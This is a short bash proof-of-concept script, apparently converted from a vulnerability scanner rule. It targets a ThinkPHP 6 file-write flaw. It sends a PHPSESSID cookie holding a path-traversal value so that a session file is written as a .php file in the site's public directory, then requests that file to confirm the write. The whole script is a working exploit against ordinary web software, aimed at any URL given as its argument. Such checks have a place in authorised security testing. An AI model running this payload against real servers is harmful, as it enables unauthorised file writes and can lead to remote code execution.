#!/bin/bash
# Converted from pocs\thinkphp-v6-file-write.yml

f1=$(( $RANDOM % (900000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/$f1.php"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/" "Cookie:PHPSESSID=../../../../public/$f1.php"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe GET "$1/$f1.php"
